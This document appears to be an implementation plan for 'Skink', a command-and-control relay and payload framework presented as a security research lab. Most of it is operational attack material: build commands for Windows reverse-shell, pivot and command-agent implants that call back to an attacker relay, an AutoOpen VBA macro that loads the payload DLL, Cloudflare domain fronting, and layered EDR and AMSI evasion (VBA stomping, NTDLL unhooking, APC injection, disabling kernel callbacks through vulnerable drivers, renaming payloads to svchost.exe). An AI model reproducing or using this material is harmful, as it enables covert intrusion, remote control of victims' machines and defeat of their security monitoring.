# Skink — Implementation Plan

**Legend:** `🏠 SKINK` = built into skink, works today · `🔧 EXTERNAL` = skink + external tools · `📚 RESEARCH` = reference, not directly implementable

**Context:** Security research lab. Attacker machine runs the relay and operator tools.
Target endpoints run payloads that connect back through the relay.
Traffic is tunneled through CDN (Cloudflare/CloudFront) for stealth.

**Prerequisite:** `skink` binary at `~/.local/bin/skink` (source at this repo root).
All `skink payload` commands MUST be run from the repo root (the directory
containing `go.mod`). See `./setup-skink.sh` for automated environment setup.

---

## Phase 1: Relay Infrastructure `🏠 SKINK` + `🔧 EXTERNAL`

### 1.1 Deploy cloud VPS relay `🏠 SKINK`

Use `./skink-relay.service` (systemd unit in this directory). The relay supports
both CLI flags and optional YAML config via `--config PATH` (see `skink-relay.yaml`).

```bash
# Copy service and env template
scp skink-relay.service relay.env.example user@relay-a.lab.local:
scp ~/.local/bin/skink user@relay-a.lab.local:/usr/local/bin/

# On relay:
sudo cp skink-relay.service /etc/systemd/system/
sudo cp relay.env.example /etc/skink/relay.env
sudo vi /etc/skink/relay.env   # set SKINK_PASS and STATE_KEY
sudo systemctl daemon-reload
sudo systemctl enable --now skink-relay
```

**Firewall:**
| Port | Protocol | Purpose |
|---|---|---|
| 9009–9013 | TCP | File transfer relay |
| 9090 | TCP | Tunnel control |
| 9091 | TCP + UDP | Tunnel data (adds +1 to `--tunnel-port`) |
| 8080 | TCP | HTTP proxy / WSS endpoint |

### 1.2 Cloudflare CDN + Workers C2 architecture `🔧 EXTERNAL`

Three-tier infrastructure (2024–2025 best practice):

```
Payload → Cloudflare Worker → Cloudflare Tunnel → Relay (internal, no public ports)
           (edge compute)     (zero trust)        (VPS or laptop)
```

**Tier 1 — Cloudflare Worker (redirector + domain fronting):**
- Worker URL: `https://c2-name.workers.dev` (free tier: 100K req/day)
- Custom header validation (`X-RT-C2: shared-secret`) — rejects all other traffic
- Domain fronting: traffic appears as HTTPS to `*.workers.dev` (high-reputation CDN domain)
- Can route to multiple backends (C2 vs file server vs honeypot)
- **No relay-side config needed** — Worker is serverless JavaScript at Cloudflare edge

```js
// Worker index.js — validates custom header, routes to relay tunnel
export default {
  async fetch(request) {
    if (request.headers.get("X-RT-C2") === "SHARED_SECRET") {
      return fetch("https://relay-tunnel.example.com", request);
    }
    return Response.redirect("https://www.cloudflare.com", 302);
  }
};
```

**Tier 2 — Cloudflare Zero Trust Tunnel:**
- `cloudflared` daemon runs on relay VPS — **no ports exposed to internet**
- Tunnel auto-updates on restart; Worker can auto-refresh
- Service token (`CF-Access-Client-Id` + `CF-Access-Client-Secret`) authenticates Worker→Tunnel
- Zero Trust application policy: only the Worker can access the tunnel

```bash
# On relay VPS:
cloudflared tunnel create skink-relay
cloudflared tunnel route dns skink-relay relay-tunnel.example.com
cloudflared tunnel run --url http://localhost:8080 skink-relay
```

**Tier 3 — Relay (no public ports, internal only):**
```bash
skink --pass R_PASS relay --tunnel-port 9090 --tunnel-http-port 8080
```
The relay's HTTP proxy (8080) handles WSS upgrades. The Worker forwards to port 8080 via the tunnel. The relay's TCP ports (9090, 9009) are **not exposed to the internet** — only the tunnel endpoint is reachable.

**Deployment automation (Terraform + Ansible):**
| Tool | Purpose |
|---|---|
| [SkyFall-Pack](https://github.com/nickvourd/skyfall-pack) | Go-based Worker config generator + Terraform + Ansible for full C2 infra |
| Terraform | Provision Azure/DigitalOcean VMs |
| Ansible | Configure relay, cloudflared, systemd units |
| `wrangler` CLI | Deploy Cloudflare Worker (`npm create cloudflare && wrangler deploy`) |

**Basic CDN cloaking (no Worker — simpler setup):**
- Point `relay-a.lab.local` DNS through Cloudflare (orange cloud)
- Cloudflare → forwards to VPS IP:8080 (HTTP proxy / WSS endpoint)
- Trigger: `skink tunnel --transport wss` on the client/payload side

**No relay-side WSS configuration needed** — the relay's HTTP proxy on 8080
already handles WebSocket upgrades. The client's `--transport wss` dials
`wss://relay-a.lab.local:8080/tunnel`.

---

## Phase 2: Payload Generation `🏠 SKINK`

All payloads are built from the **skink source tree root** (the directory
with `go.mod`).

### 2.1 Reverse shell (EXE) `🏠 SKINK`

```bash
cd /path/to/skink/repo
skink payload shell \
    --relay relay-a.lab.local:9090 \
    --pass YOUR_RELAY_PASSWORD \
    --transport wss \
    --dummy-traffic 30s \
    --heartbeat 30 \
    --jitter 0.6 \
    --garble \
    --os windows --arch amd64 \
    -o shell-payload.exe
```

**Operator side** — connect to the relay's public port when the shell spawns:
```bash
nc relay-a.lab.local <allocated-port>
```

### 2.2 SOCKS5 pivot (EXE) `🏠 SKINK`

```bash
skink payload socks \
    --relay relay-a.lab.local:9090 \
    --pass YOUR_RELAY_PASSWORD \
    --transport wss \
    --garble \
    --os windows --arch amd64 \
    -o pivot-payload.exe
```

**Operator side** — the relay allocates a public SOCKS5 port:
```bash
curl --socks5 relay-a.lab.local:<port> http://internal-target
```

### 2.3 Command agent (EXE) `🏠 SKINK`

```bash
skink payload exec \
    --relay relay-a.lab.local:9090 \
    --pass YOUR_RELAY_PASSWORD \
    --transport wss \
    --garble \
    --os windows --arch amd64 \
    -o agent-payload.exe
```

**Operator side:**
```bash
skink exec --server relay-a.lab.local:9090 --pass YOUR_RELAY_PASSWORD -- whoami
```

### 2.4 DLL payload (for macro injection) `🏠 SKINK`

Requires **mingw-w64** toolchain on the build machine.
```bash
# Install (Ubuntu/Debian)
sudo apt install mingw-w64

# Build the DLL
cd /path/to/skink/repo
skink payload dll \
    --relay relay-a.lab.local:9090 \
    --pass YOUR_RELAY_PASSWORD \
    --transport wss \
    --garble \
    --os windows --arch amd64 \
    -o tunnel.dll
```

The DLL exports a single function: **`StartTunnel()`**.

| Field | Value |
|---|---|
| Export name | `StartTunnel()` |
| Calling convention | c-shared (C ABI) |
| Parameters | None (config is baked into the binary) |
| Return | Returns when tunnel exits |

---

## Phase 3: Macro Injection `🔧 EXTERNAL`

### 3.1 Core VBA pattern `🔧 EXTERNAL`

```vba
' 64-bit Office (PtrSafe required)
Private Declare PtrSafe Sub StartTunnel Lib "C:\path\to\tunnel.dll" ()

' 32-bit Office
' Private Declare Sub StartTunnel Lib "C:\path\to\tunnel.dll" ()

Sub AutoOpen()
    On Error Resume Next
    StartTunnel
End Sub
```

- **Word:** `AutoOpen` fires when the document opens
- **Excel:** `Workbook_Open` in the `ThisWorkbook` module fires when the workbook opens

### 3.2 Advanced VBA evasion `🔧 EXTERNAL`

Modern EDRs (MDE, CrowdStrike, SentinelOne) detect basic macros via:
- Raw shellcode arrays in VBA source
- WinAPI names (`VirtualAlloc`, `CreateThread`, `RtlMoveMemory`)
- AMSI scanning of VBA runtime + spawned PowerShell processes

**Layered evasion stack for the macro wrapper:**

```vba
' ─── Layer 1: API aliasing hides intent from static scanners ───
Private Declare PtrSafe Sub CopyMem Lib "kernel32" Alias "RtlMoveMemory" ( _
    ByVal dest As LongPtr, ByVal src As LongPtr, ByVal size As LongPtr)
Private Declare PtrSafe Function AllocMem Lib "kernel32" Alias "VirtualAlloc" ( _
    ByVal addr As LongPtr, ByVal size As LongPtr, ByVal allocType As Long, ByVal protect As Long) As LongPtr
Private Declare PtrSafe Sub PatchMem Lib "kernel32" Alias "RtlFillMemory" ( _
    ByVal dest As LongPtr, ByVal size As Long, ByVal val As Byte)

' ─── Layer 2: Encrypted strings — no "winmgmts:" or "Win32_Process" in source ───
' Use XOR + Caesar Cipher on all WMI/PowerShell strings.
' Decrypt at runtime inside the macro, never as static literals.

' ─── Layer 3: AMSI bypass BEFORE any PowerShell spawn ───
' Patch AmsiScanBuffer in VBA memory via RtlFillMemory.
' Less-flagged API alternative to VirtualProtect + WriteProcessMemory.

' ─── Layer 4: PowerShell spawned via WMI (not Shell) ───
' WMI spawns are less monitored than Shell("powershell.exe ...")
' Add -WindowStyle Hidden -ExecutionPolicy Bypass

' ─── Layer 5: VBA stomp with EvilClippy ───
' Replaces VBA source with benign "Hello World", keeps compiled p-code.
# After creating the .docm:
evilclippy -s hello.bas malicious.docm -o clean.docm
# Result: AV scans see "Hello World" source; Word executes compiled malicious p-code.
```

**Key tools and references:**

| Technique | Tool/Reference | Notes |
|---|---|---|
| Multi-layer VBA encoding | XOR + Caesar Cipher + base64 | Test against target EDR before deployment |
| API aliasing | `Declare ... Alias "RtlMoveMemory"` as `CopyMem` | Evades signature scans for known API names |
| AMSI bypass | Patch `AmsiScanBuffer` via `RtlFillMemory` | Less flagged than `VirtualProtect` + `WriteProcessMemory` |
| WMI process spawn | `winmgmts:\\.\root\cimv2:Win32_Process` | Evades `Shell("powershell")` heuristics |
| VBA stomping | [EvilClippy](https://github.com/outflanknl/EvilClippy) | Compiled p-code executes; source is benign |
| Fileless VBA (Ivy) | [Ivy framework](https://github.com/optiv/Ivy) | Programmatic VBA via AccessVBOM — bypasses "Disable all Macros" |
| Full EDR evasion chain | [solid-macro](https://github.com/noderaven/solid-macro) | HellsGate syscalls, HWBP AMSI, ETW zero, EarlyBird APC — OSEP-grade study artifact |
| Test without VT | [antiscan.me](https://antiscan.me) | Don't upload to VirusTotal (shares samples with vendors) |

---

## Phase 4: OPSEC Hardening `🏠 SKINK` + `🔧 EXTERNAL` + `📚 RESEARCH`

### 4.1 Obfuscation matrix `🏠 SKINK`

| Technique | Flag / Command | Effect |
|---|---|---|
| Symbol + string obfuscation | `--garble` | Scrambles Go symbols, obfuscates string literals, strips build ID |
| Control-flow obfuscation | `--garble` (auto) | Wraps function bodies in opaque predicates via `GARBLE_EXPERIMENTAL_CONTROLFLOW=1` env to garble |
| Symbol + DWARF stripping | auto on all builds | `-s -w` ldflags applied to every payload — removes symbol table and debug info |
| In-memory execution (Linux) | `--memexec` | True disk-less via `memfd_create` + `execveat` |
| In-memory execution (Windows) | `--memexec` | Falls back to temp file → exec → delete (NOT truly disk-less) |
| Traffic padding | `--dummy-traffic 30s` | Breaks silence patterns (defeats ML classifiers) |
| Heartbeat jitter | `--jitter 0.6` | Randomizes beacon timing |
| WSS transport | `--transport wss` | Cloaks as Chrome WebSocket (uTLS JA3) |
| CDN fronting | Cloudflare/CloudFront | Hides relay origin behind high-reputation domain |
| Compression | `--compress gzip` | Reduces bandwidth footprint |

### 4.2 Anti-detection checklist `🏠 SKINK` + `🔧 EXTERNAL`

| Item | Status |
|---|---|---|
| Never use UPX on implants | ✅ — triggers AV signatures |
| Use `--garble` on every payload | ✅ — literal obfuscation + `GARBLE_EXPERIMENTAL_CONTROLFLOW=1` for function-body scrambling (automatic) |
| `-s -w` stripping on every payload build | ✅ — automatic; removes symbol table + DWARF debug info |
| Use `--transport wss` behind Cloudflare Worker | ✅ — masks destination and protocol |
| Match DLL architecture to Office version | ✅ — 64-bit DLL for 64-bit Office |
| Bake config into binary (no runtime args) | ✅ — `--pass`/`--relay` injected via ldflags |
| MemoryDenyWriteExecute=yes blocks `--memexec` on Linux | ⚠️ — set to `no` if using memexec |

### 4.3 Go binary post-compromise evasion `🏠 SKINK` + `🔧 EXTERNAL`

**Garble is not enough alone.** In 2025, tools like Google Mandiant's
[GoStringUngarbler](https://github.com/mandiant/GoStringUngarbler) and
[Ungarble](https://github.com/invokere/ungarble) (Binary Ninja plugin)
can **automatically deobfuscate garble -literals strings** via emulation
of the decrypting subroutines. Defense requires stacking multiple layers:

| Layer | Technique | Tool / Flag | Status |
|---|---|---|---|
| 1. Compile-time obfuscation | `--garble -literals -tiny -seed=random` | `skink payload --garble` | `🏠 SKINK` |
| 2. Control-flow obfuscation | `GARBLE_EXPERIMENTAL_CONTROLFLOW=1` env to garble | `skink payload --garble` (automatic) | `🏠 SKINK` |
| 3. Symbol + DWARF stripping | `-s -w` ldflags on every build | `skink payload` (automatic) | `🏠 SKINK` |
| 4. Shellcode wrapping | Convert payload to shellcode + encrypt | [Donut](https://github.com/TheWover/donut) (PE→shellcode) + XOR/AES | `🔧 EXTERNAL` |
| 5. Indirect syscalls | Bypass user-mode EDR hooks | [acheron](https://github.com/scrt/acheron) (Go syscall library) | `🔧 EXTERNAL` |
| 6. AMSI + ETW bypass | Patch `AmsiScanBuffer` + zero `EtwEventWrite` | Custom loader in C/Zig calling the Go payload | `🔧 EXTERNAL` |
| 7. API hashing | Resolve WinAPI by hash, not name | Static imports are a detection surface | `📚 RESEARCH` |
| 8. Phantom technique | Suspend Windows Event Log service threads | Prevents telemetry during payload execution | `🔧 EXTERNAL` |

**Loader pattern (C/Zig → Go payload):**
```
loader.exe (C/Zig, small, no Go runtime signature)
  ├─ Unhook NTDLL (.text from disk → overwrite EDR hooks)
  ├─ Patch AMSI + ETW
  ├─ Resolve syscalls (HellsGate / direct SSN from ntdll.dll)
  ├─ Decrypt embedded Go payload (AES-256-CTR)
  ├─ Inject via EarlyBird APC (PPID-spoofed dllhost.exe)
  └─ Go payload runs → connects to relay via WSS
```

**Key references:**

| Reference | Relevance |
|---|---|
| [Protect Loader](https://github.com/protect-loader/protect-loader) | Go shellcode loader with indirect syscalls, AMSI/EDR bypass, Phantom |
| [solid-macro](https://github.com/noderaven/solid-macro) | OSEP-grade VBA chain: HellsGate, HWBP AMSI, ETW zero, EarlyBird APC |
| [GoStringUngarbler](https://github.com/mandiant/GoStringUngarbler) | Proves garble strings are reversible — combine with Donut + encryption |
| [Nightmare-Eclipse](https://github.com/Nightmare-Eclipse) | Defender signature blocker via `NtCreateFile` + `LockFileEx` |
| [ScareCrow](https://github.com/optiv/ScareCrow) | EDR evasion framework: unhooking, syscalls, code signing spoofing |

### 4.3 Detection surfaces and mitigations `🏠 SKINK`

| Surface | Threat | Mitigation |
|---|---|---|
| File on disk | AV static scan | `--garble` obfuscation; DLL in-memory execution (reflective loading, out of scope) |
| TCP connection to non-CDN IP | NetFlow / firewall | `--transport wss` behind Cloudflare |
| Beacon interval predictability | ML traffic classifier | `--jitter 0.6` + `--dummy-traffic 30s` |
| "Skink" magic bytes in binary | YARA rules | `--garble` — magic bytes and error strings are obfuscated |
| Process name in task manager | Manual inspection | Renamed payload (`-o svchost.exe`) |

### 4.4 2026 Attack Layer Evolution `📚 RESEARCH`

**The battlefield has shifted from user-mode hooks to kernel-level telemetry.** EDRs
responded to indirect syscalls and ntdll unhooking by moving their detection BELOW
user-mode — into kernel callbacks and ETW Threat Intelligence. The call stack is now
the primary battleground.

#### 4.4.1 Call-Stack Spoofing `📚 RESEARCH` (Post-2025 Frontier)

| Technique | Author/Date | Mechanism | EDRs Defeated |
|---|---|---|---|
| [LACUNA Chain](https://github.com/MazX0p/LACUNA-Chain) | MazX0p, Jun 2026 | Six-layer ghost frames via `.pdata` lacunae (executable DLL regions with no unwind metadata) | Elastic, Bitdefender, Kaspersky — full bypass |
| [BYOUD-Gap](https://klezvirus.github.io/posts/Byoud/) | klezVirus, Mar 2026 | Zero-modification `.pdata` gaps — addresses between `RUNTIME_FUNCTION` entries treated as leaf frames | CET-compliant; defeats `RtlVirtualUnwind` |
| [CET Enum Trampolining](https://github.com/MrTiz/CET-Enum-CallStack-Spoofer) | MrTiz, Jul 2026 | Thread pool + `EnumSystemLocalesEx` callback + `jmp`-based context switch | Intel CET hardware enforcement bypass via `RDSSPQ`/`INCSSPQ` |

**Key insight for payloads:** The Go runtime leaves a large call-stack footprint.
A Go binary's `syscall` will have `runtime.syscall`, `runtime.asmcgocall`, etc. in
the call chain — trivially identifiable as non-system code. For post-2025 ops, the
payload should be loaded through a C/Zig stub that presents a clean stack:
`ntdll → kernelbase → kernel32 → thread pool → enum callback → syscall`.

#### 4.4.2 BYOVD — Kernel Callback Removal `📚 RESEARCH`

BYOVD went from advanced technique to ransomware standard in 2026. An attacker
with a signed-but-vulnerable driver (RTCore64, GIGABYTE GDRV, EnCase EnPortv)
can:

1. **Enumerate EDR kernel callbacks** — `PsSetCreateProcessNotifyRoutine`,
   `PsSetCreateThreadNotifyRoutine`, `PsSetLoadImageNotifyRoutine` arrays
2. **Surgically silence specific callbacks** — zero the slot, run payload, restore
3. **Bypass PPL** — PPL only protects against user-mode; kernel-mode code accesses
   `_EPROCESS` directly
4. **Hide driver bytes** — wordlist substitution cipher (256-word dictionary encodes
   driver as ordinary English text)

**Tooling:** [kcallback](https://github.com/oioio-space/kcallback) (Go package for
enumeration + removal), EDRSandBlast, PPLKiller, Backstab.

**Defense:** HVCI/Memory Integrity enabled on every endpoint. No defense catches
legitimately-signed vulnerable drivers that expose arbitrary kernel R/W IOCTLs.

#### 4.4.3 Sleep Obfuscation Arms Race `📚 RESEARCH`

| Generation | Technique | Detection that catches it |
|---|---|---|
| Gen 1 | `Sleep()` | Trivial to flag `DelayExecution` wait reason |
| Gen 2 | Ekko (`CreateTimerQueueTimer` + `NtContinue` ROP chain) | Hunt-Sleeping-Beacons v2: timer callback dispatcher address in stack |
| Gen 3 | FOLIAGE (APC chain + KsecDD kernel encryption) | Hunt-Sleeping-Beacons v2: `KiUserApcDispatcher` in stack |
| Gen 4 | `WaitForSingleObject` (UserRequest wait reason) | Still detectable via ETW Kernel-Memory EventID 98 (page protection transitions) |
| Gen 5 | At-execution return-address spoofing during sleep chain | Not yet deployed in any public EDR |

**Fundamental invariant:** every sleep obfuscation MUST change page protections
(RX→RW→sleep→RW→RX for Ekko, RX→NOACCESS→sleep→RX for FOLIAGE). ETW-Ti
captures `NtProtectVirtualMemory` at the kernel — no userland hook can intercept.
The VAD (Virtual Address Descriptor) shows `private commit` regardless of current
protection state.

**For payloads:** combine sleep obfuscation with LACUNA-style call-stack spoofing
so that even if the protection change is flagged, the call chain shows only
signed-DLL frames.

#### 4.4.5 Novel C2 Channels `📚 RESEARCH`

Attackers are abandoning attacker-owned infrastructure for **legitimate platform abuse** —
where C2 traffic is indistinguishable from normal enterprise SaaS activity.

**Living-off-trusted-platforms:**
| Technique | Platform | Detection difficulty |
|---|---|---|
| [HollowGraph](https://thehackernews.com/2026/07/hollowgraph-malware-hides-c2-and-stolen.html) (Jul 2026) | Microsoft 365 Graph API — calendar events dated 2050 as C2 dead drop | Near-zero. Traffic is authenticated O365 Graph API calls. |
| [msaRAT](https://thehackernews.com/2026/07/chaos-ransomware-uses-msarat-to-route.html) (Jul 2026) | Victim's own Chrome/Edge via DevTools Protocol + WebRTC → Twilio TURN | Browser calling Cloudflare + Twilio. No attacker IP. |
| [Aeternum C2](https://thehackernews.com/2026/02/aeternum-c2-botnet-stores-encrypted.html) (Feb 2026) | Polygon blockchain for command storage | Takedown-proof. No single C2 server. |
| DragonForce Backdoor.Turn (Jun 2026) | Microsoft Teams relays as C2 transport | Teams traffic in enterprise environment. |

**Key insight for relay design:** The skink relay's WSS transport through Cloudflare is
already good, but the 2026 cutting edge is avoiding ANY attacker-owned infrastructure
entirely. Future skink deployments could use the relay's REST API as a Graph-like dead
drop (poll for commands, POST results) behind Cloudflare Workers — no persistent
WebSocket, just authenticated HTTPS requests that look like normal API traffic.

#### 4.4.6 Telemetry Complexity Attacks `📚 RESEARCH` — Denial-of-Analysis (New Class)

Published November 2025 (arxiv 2511.04472v2). A completely different evasion paradigm:
**don't hide from EDRs — overwhelm their data pipeline.**

Instead of avoiding detection, generate pathological but VALID telemetry that exploits
limits in serialization, storage, and rendering:

- Recursively spawn child processes → deeply nested JSON/BSON events → exceed
  serialization recursion limits → report truncated or missing
- Generate high-volume legitimate API calls → exceed document size caps in
  MongoDB/Elasticsearch → events silently dropped
- Target JSON/BSON encoder limits (max nesting depth, document size caps)

**Impact:** 7 of 12 tested products failed. Two CVEs assigned (CVE-2025-61301 and
CVE-2025-61303). CAPEv2 sandbox (used by VirusTotal) vulnerable — deeply nested
behavior data triggers MongoDB BSON limits → analysis report incomplete.

**For payloads:** Pre-execution phase could spawn benign noise processes to fill
EDR telemetry buffers before the actual payload runs. The payload's activity
arrives after the pipeline is saturated and gets silently dropped.

#### 4.4.7 Kernel Driver Exploitation `📚 RESEARCH` — Latest Primitives (2025–2026)

| CVE / Technique | Target | Primitive | Date |
|---|---|---|---|
| CVE-2024-21338 | Windows 11 AppLocker driver (`appid.sys`) | IOCTL `AipSmartHashImageFile` overwrites `PreviousMode` in ETHREAD → kernel R/W | Apr 2025 |
| CVE-2026-21248 | Hyper-V VMBus channel | Malicious VHDX `PageCount > MAX_CHANNEL_PAGES` → heap overflow → Ring -1 backdoor via `hvax64.exe` replacement | 2026 |
| Ghost Patch Registry | Windows Update reporting | Forge `HKLM\...\HyperV\Security\PatchLevel = 202602` → Nessus/Qualys report "Fully Patched" | 2026 |
| ALPC Blind Attacks | AV/EDR ALPC connections | Kernel driver modifies `CommunicationInfo` → spoof or blind server connections (3 variants) | Jan 2024 |
| Telemetry Killer | DiagTrack + WFP | `EDRSilencer` blocks EDR network traffic via WFP; `EDR-Freeze` suspends monitoring via Windows Error Reporting | 2025 |

**For payloads:** The AppLocker driver primitives (CVE-2024-21338) are particularly
relevant — `appid.sys` is a Microsoft-signed driver present on every Win11 system.
No vulnerable third-party driver needed. Post-compromise, a kernel R/W primitive
enables:
1. Disable Defender via token manipulation (no process termination, no PatchGuard trigger)
2. Remove EDR kernel callbacks from `PspCreateProcessNotifyRoutine` arrays
3. Install ghost patches (registry forgery) to hide unpatched vulnerabilities

#### 4.4.8 ALPC Blind Attacks `📚 RESEARCH` (Kernel-Level AV/EDR Disruption)

Arxiv research (Jan 2024) demonstrated three kernel-driver attacks on ALPC
(Asynchronous Local Procedure Call) — the IPC mechanism AV/EDR use to communicate
between user-mode service and kernel driver:

1. **Spoofing attack:** Modify `ClientCommunicationPort→CommunicationInfo→ConnectionPort` 
   → client connects to attacker-controlled server. Legitimate server blinded.
2. **Termination attack:** Same as #1, then terminate the blinded server process.
   No "wrong port" error remains.
3. **Server-side spoofing:** Modify `ServerCommunicationPort→CommunicationInfo→ConnectionPort`
   → all messages to legitimate server redirected to attacker.

**Detection:** `!alpc` WinDBG instruction reveals wrong-port messages. ALPChecker
tool scans live ALPC connections for mismatches. No production EDR monitors this
surface today.

#### 4.4.9 Cloudflare Abuse: Subdomain Trust (2026) `📚 RESEARCH`

Cloudflare Workers + Pages + Tunnels + R2 became the dominant phishing/C2
infrastructure in 2024-2026:

| Platform | Abuse Pattern | Defender Blind Spot |
|---|---|---|
| `*.workers.dev` | AsyncRAT C2 live for 59+ days despite ThreatFox IOCs | Enterprise URL filters rate workers.dev as "benign" |
| `*.trycloudflare.com` | Phishing kits + tunnels — **overwhelmingly attacker-used** | Blockable without breaking legitimate use |
| `*.pages.dev` | Static phishing kit hosting (Outlook/M365 impersonation) | Same as workers.dev — trusted parent domain |
| R2 storage | POST harvested credentials to S3-compatible bucket | Traffic to `r2.cloudflarestorage.com` indistinguishable from legitimate |
| Underminr (Apr 2026) | Cross-tenant routing through shared CDN edge IPs | Bypasses "Cloudflare IPs only" origin firewall |

**Policy recommendations for relay infrastructure:**
- **Block** `*.trycloudflare.com` entirely (almost zero legitimate production use)
- **Block** direct `r2.cloudflarestorage.com` from non-developer subnets
- **Monitor** (don't block) `*.workers.dev` and `*.pages.dev` — filter per-subdomain, not per-domain
- **Enforce** Cloudflare Tunnel or mTLS (`Authenticated Origin Pulls`) for relay origin — prevents Underminr-style cross-tenant routing
- **Don't blanket-block** Cloudflare CDN edge IPs — breaks half the internet
- **Report** phishing to cloudflare.com/abuse — takedown within 4-24 hours for clear cases

---

## Phase 5: Operational Verification `🏠 SKINK`

### 5.1 Smoke test `🏠 SKINK` (before deployment)

```bash
# Start local relay
skink --pass testpass relay --tunnel-port 9090 --tunnel-http-port 8080 --metrics-port 9092

# In another terminal: run payload (from repo root)
skink payload shell --relay 127.0.0.1:9090 --pass testpass -o test-payload
./test-payload &

# Connect and verify
nc 127.0.0.1 10000
echo PING
# Should see: PING (echoed back by /bin/sh)
```

### 5.2 Full lab suite `🏠 SKINK`

```bash
cd /path/to/skink/repo
podman start skink-sim
podman exec skink-sim /lab/verify-core.sh    # 33 checks — relay, send/receive, tunnels
podman exec skink-sim /lab/verify-payload.sh # 6 checks — shell, exec, SOCKS5 with front-port
```

### 5.3 Multi-hop relay chain `🏠 SKINK`

```bash
# Relay A (public-facing, behind Cloudflare — see Phase 1.2)
skink --pass R_PASS relay --tunnel-port 9090 --tunnel-http-port 8080 --upstream relay-b.internal:9090

# Relay B (mid-hop)
skink --pass R_PASS relay --tunnel-port 9090 --upstream relay-c.internal:9090

# Relay C (closest to operator)
skink --pass R_PASS relay --tunnel-port 9090

# Client/Payload connects to Relay A (the Cloudflare-fronted endpoint)
skink tunnel --server relay-a.lab.local:9090 --transport wss --type socks5
```

**How chaining works:**
```
Target ← Client/Payload → Cloudflare CDN → Relay A (WSS:8080) --(TCP/yamux)--> Relay B --(TCP/yamux)--> Relay C
```

- **Public-facing hop (Relay A → Cloudflare):** The client/payload dials
  `wss://relay-a.lab.local:8080/tunnel`. Cloudflare proxies this to the relay's
  HTTP port (8080). Relay A performs the PAKE handshake and WSS upgrade.
- **Internal hops (Relay A → B → C):** Each `--upstream` hop uses TCP + yamux
  (`comm.Dial`). The upstream connection honors `--socks5`/`--connect` proxy
  but does NOT use WSS/QUIC — upstream hops are always TCP.
- **OPSEC property:** Each relay only sees its immediate neighbor's IP. Relay A
  sees Cloudflare; Relay B sees Relay A; Relay C sees Relay B. No single hop
  knows the full path.

### 5.4 Multi-hop + Cloudflare (full stealth chain) `🏠 SKINK` + `🔧 EXTERNAL`

```bash
# ── Relay A: Cloudflare-fronted (public) ──
# On relay-a.lab.local:
skink --pass R_PASS relay \
    --tunnel-port 9090 \
    --tunnel-http-port 8080 \
    --upstream relay-b.internal:9090 \
    --metrics-port 9092

# DNS: relay-a.lab.local → Cloudflare (orange cloud) → VPS IP:8080

# ── Relay B: internal mid-hop ──
skink --pass R_PASS relay \
    --tunnel-port 9090 \
    --upstream relay-c.internal:9090

# ── Relay C: closest to operator ──
skink --pass R_PASS relay \
    --tunnel-port 9090 \
    --tunnel-http-port 8080

# ── Payload (target) ──
# Built with:
skink payload socks \
    --relay relay-a.lab.local:9090 \
    --pass R_PASS \
    --transport wss \
    --dummy-traffic 30s \
    --jitter 0.6 \
    --garble \
    --os windows --arch amd64
```

**Traffic flow:**
```
Payload (WSS) → Cloudflare CDN → Relay A:8080 → [TCP/yamux] → Relay B:9090 → [TCP/yamux] → Relay C:9090
Operator ← Relay C ← [yamux] ← Relay B ← [yamux] ← Relay A ← Cloudflare ← Payload
```

**What each observer sees:**
| Observer | Sees |
|---|---|
| Network monitor (target side) | WSS to `relay-a.lab.local` (Cloudflare CDN IP) — looks like Chrome WebSocket |
| Cloudflare | Connection to Relay A:8080 — a WebSocket upgrade |
| Relay A | Cloudflare's IP as the client; connects upstream to Relay B |
| Relay B | Relay A's IP; connects upstream to Relay C |
| Relay C | Relay B's IP as the client; operator connected here |

---

## Doc Corrections `🏠 SKINK`

| Original (doc) | Reality |
|---|---|
| `skink payload dll --relay ... --token <secret>` | `--token` does not exist. Use `--pass <relay-password>`. |
| `--memexec` is disk-less on Windows | Falls back to temp file + exec + delete (Linux only is truly disk-less). |
| `skink noise-keygen --out FILE` | `--out` does not exist. Use `skink noise-keygen > FILE`. |
| `skink route-test` | Command does not exist. |
| Relay YAML config (`skink-relay-max.yaml`) | Relay now supports `--config PATH` for YAML config (`RelayConfigFile` struct in `protocol.go`). See `configs/skink-relay.yaml`. |
| `--upstream` honors `--transport wss` | `RelayHop` always uses TCP + yamux. WSS only applies to client→relay connections. |
